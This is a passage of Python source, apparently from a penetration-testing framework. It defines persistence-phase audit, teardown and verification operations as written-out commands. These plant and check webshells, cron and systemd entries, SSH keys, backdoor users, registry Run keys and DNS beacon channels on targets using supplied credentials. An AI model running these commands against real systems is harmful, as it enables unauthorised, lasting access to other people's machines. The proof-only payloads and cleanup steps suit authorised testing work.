            "{name}",
            "/etc/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "User Account Audit",
          "label": "User Account Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_user_account_audit_getent.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "getent",
          "args": [
            "passwd"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Init Dir Audit",
          "label": "Init Dir Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_init_dir_audit_ls.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "/etc/init.d/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Running Persistence Verify",
          "label": "Running Persistence Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_running_persistence_verify_ps.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ps",
          "args": [
            "aux"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.persistence-teardown",
      "phase": "persistence",
      "label": "PERSISTENCE TEARDOWN",
      "summary": "Cleanly remove planted persistence artifacts",
      "risk": "R0",
      "noise": "silent",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "name",
          "type": "text",
          "required": false,
          "default": "tsupd"
        }
      ],
      "operations": [
        {
          "name": "Cron Remove",
          "label": "Cron Remove",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_cron_remove_crontab.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "-r"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Stop Disable",
          "label": "Service Stop Disable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_service_stop_disable_systemctl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "disable",
            "--now",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Unit File Remove",
          "label": "Unit File Remove",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_unit_file_remove_rm.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "rm",
          "args": [
            "-f",
            "/etc/systemd/system/{name}.service",
            "/etc/systemd/system/{name}.timer"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Daemon Reload Final",
          "label": "Daemon Reload Final",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_daemon_reload_final_systemctl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "daemon-reload"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Profile Drop Remove",
          "label": "Profile Drop Remove",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_profile_drop_remove_rm.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "rm",
          "args": [
            "-f",
            "/etc/profile.d/{name}.sh",
            "/etc/cron.d/{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Init Entry Remove",
          "label": "Init Entry Remove",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_init_entry_remove_systemctl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "-f",
            "{name}",
            "remove"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Teardown Verify",
          "label": "Cron Teardown Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_cron_teardown_verify_crontab.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "-l"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Artifact Absence Verify",
          "label": "Artifact Absence Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_artifact_absence_verify_grep.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-r",
            "{name}",
            "/etc/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Unit Dir Absence Verify",
          "label": "Unit Dir Absence Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_unit_dir_absence_verify_ls.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "/etc/systemd/system/{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Backdoor User Remove",
          "label": "Backdoor User Remove",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_backdoor_user_remove_userdel.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "userdel",
          "args": [
            "-r",
            "{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Listener Absence Verify",
          "label": "Listener Absence Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_listener_absence_verify_ss.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-tlnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Process Absence Verify",
          "label": "Process Absence Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_teardown_process_absence_verify_ps.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ps",
          "args": [
            "aux"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.persistence-verification",
      "phase": "persistence",
      "label": "PERSISTENCE VERIFICATION",
      "summary": "Actively verify each persistence mechanism still fires",
      "risk": "R0",
      "noise": "silent",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "name",
          "type": "text",
          "required": false,
          "default": "tsupd"
        },
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "password",
          "type": "password",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Service Liveness Check",
          "label": "Service Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_service_liveness_check_systemctl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "is-active",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Timer Liveness Check",
          "label": "Timer Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_timer_liveness_check_systemctl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "is-active",
            "{name}.timer"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Liveness Check",
          "label": "Cron Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_cron_liveness_check_crontab.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "-l"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Fire Log Check",
          "label": "Service Fire Log Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_service_fire_log_check_journalctl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "journalctl",
          "args": [
            "-u",
            "{name}.service",
            "--since",
            "today",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "SSH Key Liveness Check",
          "label": "SSH Key Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_ssh_key_liveness_check_ssh.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-o",
            "BatchMode=yes",
            "-o",
            "StrictHostKeyChecking=no",
            "{username}@{rhost}",
            "id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Run Key Liveness Check",
          "label": "Run Key Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_run_key_liveness_check_nxc.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=read,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run,VALUE=TSecUpdate"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Task Liveness Check",
          "label": "Task Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_task_liveness_check_nxc.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "schtask",
            "-o",
            "ACTION=list"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Webshell Liveness Check",
          "label": "Webshell Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_webshell_liveness_check_curl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "{rhost}/uploads/shell.php?cmd=whoami"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS Channel Liveness",
          "label": "DNS Channel Liveness",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_dns_channel_liveness_dig.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "@{rhost}",
            "beacon.t.{name}",
            "TXT"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Listener Liveness Check",
          "label": "Listener Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_listener_liveness_check_ss.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-tlnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Backdoor User Liveness",
          "label": "Backdoor User Liveness",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_backdoor_user_liveness_id.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "id",
          "args": [
            "{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Verification Report Build",
          "label": "Verification Report Build",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_verification_verification_report_build_python3.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "persistence_verify.py",
            "--name",
            "{name}",
            "--out",
            "{artifacts}/persist_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    }
  ],
  "providers": [
    {
      "name": "crontab",
      "binary": "crontab"
    },
    {
      "name": "cp",
      "binary": "cp"
    },
    {
      "name": "cat",
      "binary": "cat"
    },
    {
      "name": "chmod",
      "binary": "chmod"
    },
    {
      "name": "ls",
      "binary": "ls"
    },
    {
      "name": "systemctl",
      "binary": "systemctl"
    },
    {
      "name": "journalctl",
      "binary": "journalctl"
    },
    {
      "name": "grep",
      "binary": "grep"
    },
    {
      "name": "ps",
      "binary": "ps"
    },
    {
      "name": "stat",
      "binary": "stat"
    },
    {
      "name": "bash",
      "binary": "bash"
    },
    {
      "name": "find",
      "binary": "find"
    },
    {
      "name": "ssh",
      "binary": "ssh"
    },
    {
      "name": "ssh-keygen",
      "binary": "ssh-keygen"
    },
    {
      "name": "ssh-keyscan",
      "binary": "ssh-keyscan"
    },
    {
      "name": "nxc",
      "binary": "nxc"
    },
    {
      "name": "reg.py",
      "binary": "reg.py"
    },
    {
      "name": "wmiexec.py",
      "binary": "wmiexec.py"
    },
    {
      "name": "evil-winrm",
      "binary": "evil-winrm"
    },
    {
      "name": "crackmapexec",
      "binary": "crackmapexec"
    },
    {
      "name": "atexec.py",
      "binary": "atexec.py"
    },
    {
      "name": "smbclient",
      "binary": "smbclient"
    },
    {
      "name": "sha256sum",
      "binary": "sha256sum"
    },
    {
      "name": "file",
      "binary": "file"
    },
    {
      "name": "ss",
      "binary": "ss"
    },
    {
      "name": "weevely",
      "binary": "weevely"
    },
    {
      "name": "curl",
      "binary": "curl"
    },
    {
      "name": "httpx-pd",
      "binary": "httpx-pd"
    },
    {
      "name": "nuclei",
      "binary": "nuclei"
    },
    {
      "name": "dnscat2",
      "binary": "dnscat2"
    },
    {
      "name": "iodined",
      "binary": "iodined"
    },
    {
      "name": "dig",
      "binary": "dig"
    },
    {
      "name": "sliver",
      "binary": "sliver"
    },
    {
      "name": "tcpdump",
      "binary": "tcpdump"
    },
    {
      "name": "tshark",
      "binary": "tshark"
    },
    {
      "name": "nslookup",
      "binary": "nslookup"
    },
    {
      "name": "whois",
      "binary": "whois"
    },
    {
      "name": "aws",
      "binary": "aws"
    },
    {
      "name": "env",
      "binary": "env"
    },
    {
      "name": "useradd",
      "binary": "useradd"
    },
    {
      "name": "chpasswd",
      "binary": "chpasswd"
    },
    {
      "name": "usermod",
      "binary": "usermod"
    },
    {
      "name": "id",
      "binary": "id"
    },
    {
      "name": "userdel",
      "binary": "userdel"
    },
    {
      "name": "ldapsearch",
      "binary": "ldapsearch"
    },
    {
      "name": "net",
      "binary": "net"
    },
    {
      "name": "getTGT.py",
      "binary": "getTGT.py"
    },
    {
      "name": "klist",
      "binary": "klist"
    },
    {
      "name": "secretsdump.py",
      "binary": "secretsdump.py"
    },
    {
      "name": "airbase-ng",
      "binary": "airbase-ng"
    },
    {
      "name": "hostapd",
      "binary": "hostapd"
    },
    {
      "name": "dnsmasq",
      "binary": "dnsmasq"
    },
    {
      "name": "iw",
      "binary": "iw"
    },
    {
      "name": "airmon-ng",
      "binary": "airmon-ng"
    },
    {
      "name": "airodump-ng",
      "binary": "airodump-ng"
    },
    {
      "name": "dnsspoof",
      "binary": "dnsspoof"
    },
    {
      "name": "ip",
      "binary": "ip"
    },
    {
      "name": "msfvenom",
      "binary": "msfvenom"
    },
    {
      "name": "exiftool",
      "binary": "exiftool"
    },
    {
      "name": "oledump",
      "binary": "oledump"
    },
    {
      "name": "olevba",
      "binary": "olevba"
    },
    {
      "name": "python3",
      "binary": "python3"
    },
    {
      "name": "strings",
      "binary": "strings"
    },
    {
      "name": "getent",
      "binary": "getent"
    },
    {
      "name": "rm",
      "binary": "rm"
    }
  ]
}
''')


# ---- v4.0.0 phase advancement runtime ----
V4_SCHEMA_VERSION = 4
V4_RESULT_SCHEMA = "84n.phase.result.v1"
V4_PHASE_ID = "persistence"
V4_ACCEPTS = ['sessions', 'root_proof', 'credentials', 'c2_profiles', 'loot', 'payloads']
V4_ADVANCED = {'persistence.persistence-audit': [('Persistence Playbook Matrix', 'output/persist/playbook_matrix.txt', ["printf 'target=%s user=%s os=%s\\n' '{target}' '{username}' '{host}'; uname -a 2>/dev/null || true; whoami 2>/dev/null || true", 'crontab -l 2>/dev/null | head -20; ls -la /etc/systemd/system ~/.ssh 2>/dev/null | head -30; systemctl list-timers 2>/dev/null | head -20 || true'])], 'persistence.cron-persistence': [('Cron Install Verify Teardown', 'output/persist/cron_lifecycle.txt', ["mkdir -p {outdir}/artifacts; printf '*/5 * * * * id > /tmp/84n_persist_proof\\n' > {outdir}/artifacts/cron.txt; cat {outdir}/artifacts/cron.txt", "crontab -l 2>/dev/null | head -20 || true; printf 'verify: cat /tmp/84n_persist_proof\\nteardown: crontab -l | grep -v 84n_persist_proof | crontab -\\n' > {out}.lifecycle; cat {out}.lifecycle"])], 'persistence.systemd-persistence': [('Systemd Service Timer Ladder', 'output/persist/systemd_ladder.txt', ["printf '[Unit]\\nDescription=84n\\n[Service]\\nExecStart=/bin/sh -c id\\n[Install]\\nWantedBy=multi-user.target\\n' > {outdir}/artifacts/84n.service; cat {outdir}/artifacts/84n.service", "printf 'verify: systemctl status 84n.service\\nteardown: systemctl disable --now 84n.service; rm -f /etc/systemd/system/84n.service\\n'"])], 'persistence.ssh-authorized-keys': [('SSH Key Persistence Chain', 'output/persist/ssh_key_chain.txt', ["mkdir -p {outdir}/artifacts; ssh-keygen -t ed25519 -f {outdir}/artifacts/84n_key -N '' -q 2>/dev/null || true; ls -la {outdir}/artifacts/84n_key* 2>/dev/null || true", "printf 'verify: tail -1 ~/.ssh/authorized_keys\\nteardown: sed -i /84n/d ~/.ssh/authorized_keys\\n' > {out}.lifecycle; cat {out}.lifecycle"])], 'persistence.webshell-persistence': [('Webshell Verify Teardown', 'output/persist/webshell_lifecycle.txt', ['printf \'<?php echo 84n_persist; ?>\\n\' > {outdir}/artifacts/84n.php; curl -sk -m 8 -F "file=@{outdir}/artifacts/84n.php" \'{url}/upload\' 2>/dev/null | head -5 || true', 'for p in uploads/84n.php upload/84n.php 84n.php; do curl -sk -m 8 \'{url}/$p\' 2>/dev/null | grep -q \'84n_persist\' && echo "WEBSHELL {url}/$p"; done'])], 'persistence.registry-run-keys': [('Registry Persistence Ladder', 'output/persist/registry_ladder.txt', ["printf 'HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\n'; printf 'reg add ... /v 84n /d cmd.exe\\n'", "printf 'verify: reg query HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\nteardown: reg delete ... /v 84n /f\\n'"])], 'persistence.scheduled-task-windows': [('Scheduled Task Ladder', 'output/persist/scheduled_task_ladder.txt', ['printf \'schtasks /create /tn 84n /tr "cmd.exe /c whoami" /sc minute /mo 5 /f\\n\'', "printf 'verify: schtasks /query /tn 84n\\nteardown: schtasks /delete /tn 84n /f\\n'"])], 'persistence.persistence-verification': [('Persistence Inventory Verification', 'output/persist/inventory_verify.txt', ["find {outdir} -type f -name '*.txt' 2>/dev/null | sort | head -100", "find {outdir} -type f -name '*.txt' -exec cat {} + 2>/dev/null | grep -Eio '(verify|teardown|cron|systemd|authorized_keys|registry|schtasks|webshell|persist)[^ ]*' | sort | uniq -c | sort -rn | head -80"])]}

def _v4_slug(s):
    return re.sub(r"[^a-z0-9]+", "_", str(s).lower()).strip("_") or "x"

def _v4_load_bindings(inputs, run_dir):
    inputs = inputs or {}
    spec = inputs.get("input_bindings") or inputs.get("input-bindings") or os.environ.get("E84N_INPUT_BINDINGS", "")
    data = {}
    if spec:
        try:
            if isinstance(spec, str) and os.path.isfile(spec):
                data = json.loads(open(spec, encoding="utf-8").read())
            elif isinstance(spec, str) and spec.strip().startswith("{"):
                data = json.loads(spec)
        except Exception:
            data = {}
    if not data:
        one = inputs.get("input_output") or inputs.get("input-output")
        if one:
            data = {"input_output": one}
    bound = []
    tokens = {}
    bind_dir = os.path.join(run_dir, "bindings")
    if data:
        os.makedirs(bind_dir, exist_ok=True)
    for key, val in (data or {}).items():
        path = ""
        meta = {"input_key": str(key)}
        try:
            if isinstance(val, dict):
                for mk in ("output_id", "source_action", "source_timestamp", "source_capability", "source_phase"):
                    if val.get(mk) is not None:
                        meta[mk] = val.get(mk)
                cand = val.get("path") or val.get("artifact_path") or val.get("file") or val.get("out_file")
                if cand and os.path.isfile(str(cand)):
                    path = str(cand)
                elif cand and os.path.isfile(os.path.join(run_dir, str(cand))):
                    path = os.path.join(run_dir, str(cand))
                elif isinstance(val.get("lines"), list):
